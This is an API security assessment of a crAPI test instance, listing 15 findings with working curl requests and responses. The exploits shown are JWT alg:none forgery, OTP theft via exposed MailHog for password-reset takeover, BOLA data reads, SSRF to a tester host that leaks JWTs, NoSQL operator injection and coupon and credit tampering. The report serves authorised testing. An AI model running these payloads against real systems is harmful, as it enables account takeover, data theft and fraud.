# crAPI (http://HOST_GW:9819) — API Security Assessment

**Scope:** `http://HOST_GW:9819` only. Tester registered user `alice1234@example.com` (id 8) and acted as an external,
authenticated attacker. No DoS / resource-exhaustion tests were performed.

**App:** "crAPI" — React SPA + API gateway (openresty) fronting three services:
`identity/` (Spring Boot), `workshop/` (Spring Boot), `community/` (Node/Mongo), plus `chatbot/` and an
unauthenticated **MailHog** instance at `/mailhog/`. **All paths below are on port 9819.**

State changed during testing (for reproducibility): Alice password = `AliceNew1!`; Adam password reset to
`Pwned123!`; one order created (id 6); one community post created; service-request 1 status changed; credit granted.

---

## 1. CRITICAL — JWT signature *and* expiry are not validated (alg:none → auth bypass / full ATO)

Any unsigned token (`alg:none`) or an RS256 token with a garbage signature is accepted. `sub` is the only thing
trusted; `exp` is ignored. Response shows the impersonated user's full dashboard. Works against every service.

Request (forge an admin token — `sub` only):

```bash
TOK='<JWT>'
curl -s -i http://HOST_GW:9819/identity/api/v2/user/dashboard -H "Authorization: Bearer $TOK"
```

Response:

```
HTTP/1.1 200 OK
Content-Type: application/json
...
{"id":5,"name":"Admin","email":"admin@example.com","number":"9010203040","picture_url":null,
 "video_url":"data:image/jpeg;base64,B7HoBfK09fDx0A==","video_name":"Admin_video",
 "available_credit":100.0,"video_id":5,"role":"ROLE_ADMIN"}
```

Confirmed variants:
* `sub":"adam007@example.com"` → Adam's dashboard (id 1).
* RS256 header + tampered payload + signature `AAAAinvalidsignatureAAAA` → accepted (signature ignored).
* `exp` in the past → accepted. No `exp` claim at all → accepted.
* Same forged token reads Adam's orders on the **workshop** service:
  `GET /workshop/api/shop/orders/all` → Adam's order #1.

Impact: complete authentication bypass / account takeover (incl. `ROLE_ADMIN`) for any email, and email addresses are
enumerable/leaked elsewhere (see #12, #14).

---

## 2. CRITICAL — MailHog exposed unauthenticated → read any user's OTP → password-reset ATO (verified)

`GET /mailhog/api/v2/messages` needs no auth and returns every e-mail (welcome mails with VIN/pincode, OTPs,
change-email tokens).

```bash
curl -s http://HOST_GW:9819/mailhog/api/v2/messages | head -c 300
```

```
HTTP/1.1 200 OK
Content-Type: text/json
{"total":6,"count":6,"start":0,"items":[{"ID":"zJLi9E50...","To":[{"Mailbox":"alice1234",...}],
 "Content":{"Headers":{...,"Subject":["crAPI OTP"],"To":["alice1234@example.com"]}},
 "Raw":{"Data":"...Your one time generated otp is: 7807..."}}, ...
```

Verified end-to-end ATO of another user (Adam):

```bash
curl -s -X POST http://HOST_GW:9819/identity/api/auth/forget-password \
     -H 'Content-Type: application/json' -d '{"email":"adam007@example.com"}'
# -> {"message":"OTP Sent on the provided email, adam007@example.com","status":200}
# read OTP 9360 from /mailhog/api/v2/messages
curl -s -X POST http://HOST_GW:9819/identity/api/auth/v3/check-otp \
     -H 'Content-Type: application/json' \
     -d '{"email":"adam007@example.com","otp":"9360","password":"Pwned123!"}'
# -> {"message":"OTP verified","status":200}
curl -s -X POST http://HOST_GW:9819/identity/api/auth/login \
     -H 'Content-Type: application/json' -d '{"email":"adam007@example.com","password":"Pwned123!"}'
# -> 200 {"token":"...","message":"Login successful"}
```

---

## 3. HIGH — BOLA: read any user's shop order (sequential IDs) incl. payment data

`GET /workshop/api/shop/orders/{id}` performs no ownership check. Order IDs are small integers.

```bash
curl -s http://HOST_GW:9819/workshop/api/shop/orders/1 -H "Authorization: Bearer $ALICE"
```

```
{"order":{"id":1,"user":{"email":"adam007@example.com","number":"9876895423"},
  "product":{"id":1,"name":"Seat","price":"10.00",...},"quantity":2,"status":"delivered",
  "transaction_id":"ff59afe3-8617-4af2-9163-a2908d7171c4",...},
 "payment":{"transaction_id":"...","order_id":1,"amount":20,"card_number":"XXXXXXXXXXXX9541",
  "card_owner_name":"Adam","card_type":"Visa","card_expiry":"12/2027","currency":"USD"}}
```

IDs 2 (pogba006) and 3 (robot001) also returned other users' orders/card metadata.
Note: `return_order` *does* enforce ownership (403), so it is only the read that is broken.

---

## 4. HIGH — BOLA/IDOR: read any vehicle's live location + owner name/email by UUID

`GET /identity/api/v2/vehicle/{uuid}/location`. UUIDs are disclosed publicly in community posts (#14).

```bash
curl -s http://HOST_GW:9819/identity/api/v2/vehicle/4bae9968-ec7f-4de3-a3a0-ba1b2ab5e5e5/location \
     -H "Authorization: Bearer $ALICE"
```

```
{"carId":"4bae9968-ec7f-4de3-a3a0-ba1b2ab5e5e5",
 "vehicleLocation":{"id":3,"latitude":"37.746880","longitude":"-84.301460"},
 "fullName":"Robot","email":"robot001@example.com"}
```

(Other UUID `f89b5f21-7829-45cb-a650-299a61090378` → Adam's location/PII.)

---

## 5. HIGH — BOLA: read any mechanic service request / report (PII)

`GET /workshop/api/mechanic/service_request/{id}` and `GET /workshop/api/mechanic/mechanic_report?report_id={id}`
return any user's request (owner email, phone, VIN, problem text) with an attacker token.

```bash
curl -s "http://HOST_GW:9819/workshop/api/mechanic/service_request/1" -H "Authorization: Bearer $ALICE"
```

```
{"id":1,"mechanic":{"id":2,"mechanic_code":"TRAC_JME","user":{"email":"james@example.com","number":""}},
 "vehicle":{"id":5,"vin":"6NBBY70FWUM324316","owner":{"email":"admin@example.com","number":"9010203040"}},
 "problem_details":"My car Audi - RS7 is having issues.\nCan you give me a call on my mobile 9010203040,\n
 Or send me an email at admin@example.com ...","status":"inprogress",...}
```

**Report PDF BOLA:** `GET /workshop/api/mechanic/download_report?filename=report_1` (Alice owns no reports) returns
admin's PDF, containing `Vehicle VIN: 6NBBY70FWUM324316`, `admin@example.com`, `9010203040`, mechanic `james@example.com`.

**Merchant BOLA by VIN:** `GET /workshop/api/merchant/service_requests/{VIN}` is a merchant-only route but works for a
normal user and leaks all requests for any VIN, e.g. `6NBBY70FWUM324316` → admin's requests.

---

## 6. HIGH — BFLA: normal user can change any user's service-request status

`PUT /workshop/api/mechanic/service_request/{id}` is meant for mechanics; Alice updated admin's request #1.

```bash
curl -s -X PUT http://HOST_GW:9819/workshop/api/mechanic/service_request/1 \
     -H "Authorization: Bearer $ALICE" -H 'Content-Type: application/json' -d '{"status":"completed"}'
```

Re-fetch shows `"status":"completed","updated_on":"13 December, 2026, 09:24:35"` on admin's request.

---

## 7. HIGH — SSRF via `contact_mechanic` (with response reflection + token forwarding)

`POST /workshop/api/merchant/contact_mechanic` fetches the caller-supplied `mechanic_api` URL server-side and returns
the response body. OOB confirmation: target connected back to tester host `AGENT_VM:8899`.

```bash
curl -s -X POST http://HOST_GW:9819/workshop/api/merchant/contact_mechanic \
  -H "Authorization: Bearer $ALICE" -H 'Content-Type: application/json' \
  -d '{"mechanic_code":"TRAC_JHN","problem_details":"SSRF","vin":"8VAUI03PRUQ686911",
       "mechanic_api":"http://AGENT_VM:8899/ssrf-test","repeat_request_if_failed":false,"number_of_repeats":1}'
```

Response (reflected body from attacker host):

```
{"response_from_mechanic_api":{"ok":true,"ssrf":"reached"},"status":200}
```

Listener log proves the server request (note it also forwards the caller's JWT to the attacker-controlled URL):

```
GET /ssrf-test?mechanic_code=TRAC_JHN&problem_details=SSRF&vin=8VAUI03PRUQ686911... 
Host: AGENT_VM:8899
User-Agent: python-requests/2.30.0
Authorization: Bearer <JWT>.   <-- Alice's valid JWT leaked to arbitrary URL
```

---

## 8. MEDIUM/HIGH — NoSQL operator injection in coupon validation

`POST /community/api/v2/coupon/validate-coupon` accepts a Mongo query-operator object where a string is expected,
bypassing coupon validation (returns the valid coupon even when its code is unknown).

```bash
curl -s -X POST http://HOST_GW:9819/community/api/v2/coupon/validate-coupon \
  -H "Authorization: Bearer $ALICE" -H 'Content-Type: application/json' \
  -d '{"coupon_code":{"$ne":"x"}}'
```

```
{"coupon_code":"TRAC075","amount":"75","CreatedAt":"2026-12-13T09:17:17.914Z"}   [200]
```

Also true for `{"$gt":""}`, `{"$regex":".*"}`, `{"$exists":true}`. Ordinary invalid strings return 500 `{}`.

---

## 9. HIGH — Business logic / mass assignment: client-controlled coupon credit

`POST /workshop/api/shop/apply_coupon` trusts the client-supplied `amount` instead of the coupon's real value (75).
Credit jumped 100 → 5100.

```bash
curl -s -X POST http://HOST_GW:9819/workshop/api/shop/apply_coupon \
  -H "Authorization: Bearer $ALICE" -H 'Content-Type: application/json' \
  -d '{"coupon_code":"TRAC075","amount":5000}'
```

```
{"credit":5100.0,"message":"Coupon successfully applied!"}
```

---

## 10. MEDIUM/HIGH — Business logic: negative order quantity credits the user

`POST /workshop/api/shop/orders` with a negative `quantity` creates a negative-amount order and *increases* credit.

```bash
curl -s -X POST http://HOST_GW:9819/workshop/api/shop/orders \
  -H "Authorization: Bearer $ALICE" -H 'Content-Type: application/json' \
  -d '{"product_id":1,"quantity":-5}'
```

```
{"id":6,"message":"Order sent successfully.","credit":5150.0}
# order 6: quantity=-5, payment.amount=-50   (credit 5100 -> 5150)
```

---

## 11. MEDIUM — OTP endpoint has no rate limit / lock-out (4-digit OTP)

5 wrong OTPs in a row then the correct OTP still succeeds; no lockout. Combined with #2 (or a 10^4 brute force) this
is account takeover.

```
otp 1001..1005 -> HTTP 500 each
correct OTP 3654 -> {"message":"OTP verified","status":200}
```

---

## 12. MEDIUM — User enumeration

Distinct responses for registered vs unknown emails (`POST /identity/api/auth/login` and `auth/forget-password`):

```
adam007@example.com  -> {"message":"Invalid Credentials",...}          (exists)
nobody-xyz@example.com -> {"message":"Given Email is not registered! "} (absent)
forget-password adam -> {"message":"OTP Sent ... alice1234@example.com","status":200}
forget-password unknown -> {"message":"Given Email is not registered! nobody@example.com","status":404}
```

---

## 13. MEDIUM — JWT not invalidated on password change

After a password reset, the previously-issued JWT continues to work (`GET dashboard` → 200 with old token).

---

## 14. MEDIUM — Excessive data exposure in community posts

`GET /community/api/v2/community/posts/recent` discloses every author's **email** and **vehicle UUID** to any user:

```
{"posts":[{"id":"hTBAsbcKWx5Cd7veEpubHR","author":{"nickname":"Adam",
 "email":"adam007@example.com","vehicleid":"f89b5f21-7829-45cb-a650-299a61090378",...},"authorid":1,...}]}
```

These emails feed the JWT forgery (#1) and the UUIDs feed the location IDOR (#4).

---

## 15. LOW — Information disclosure

* `GET /workshop/api/mechanic/download_report?filename=report_999` →
  `{"message":"File not found at '/app/reports/report_999'."}` (internal path).
* `GET /identity/api/v2/user/videos/convert_video?video_id=1` →
  `{"message":"Thi-S endpoint S-hould be accessed only inte-Rnally. -Fine? , endpoint_url http://crapi-identity:8080/identity/api/v2/user/videos/convert_video","status":403}`
  (internal hostname leak).
* Spring validation errors leak internal class names, e.g.
  `org.springframework.validation.BeanPropertyBindingResult` (`POST /identity/api/auth/login` with short password).
* CORS: `Access-Control-Allow-Origin: *` on API responses (low impact; auth is Bearer in localStorage, not cookies).

---

## Testing notes / negatives
* `return_order` enforces ownership (403 for another user's order) — only the read is broken.
* Video GET/PUT enforce ownership (Alice gets 404 for Adam's video id 1).
* `login-with-token` (v4.0) is disabled: 403 "not available after API version 2.7".
* JWT OTP is single-use (replay of a used OTP → invalid).
* Login/coupon string SQLi attempts did not show error/time differences (identity/workshop use parameterized JPA);
  the community coupon service is Mongo → NoSQL operator injection confirmed instead.
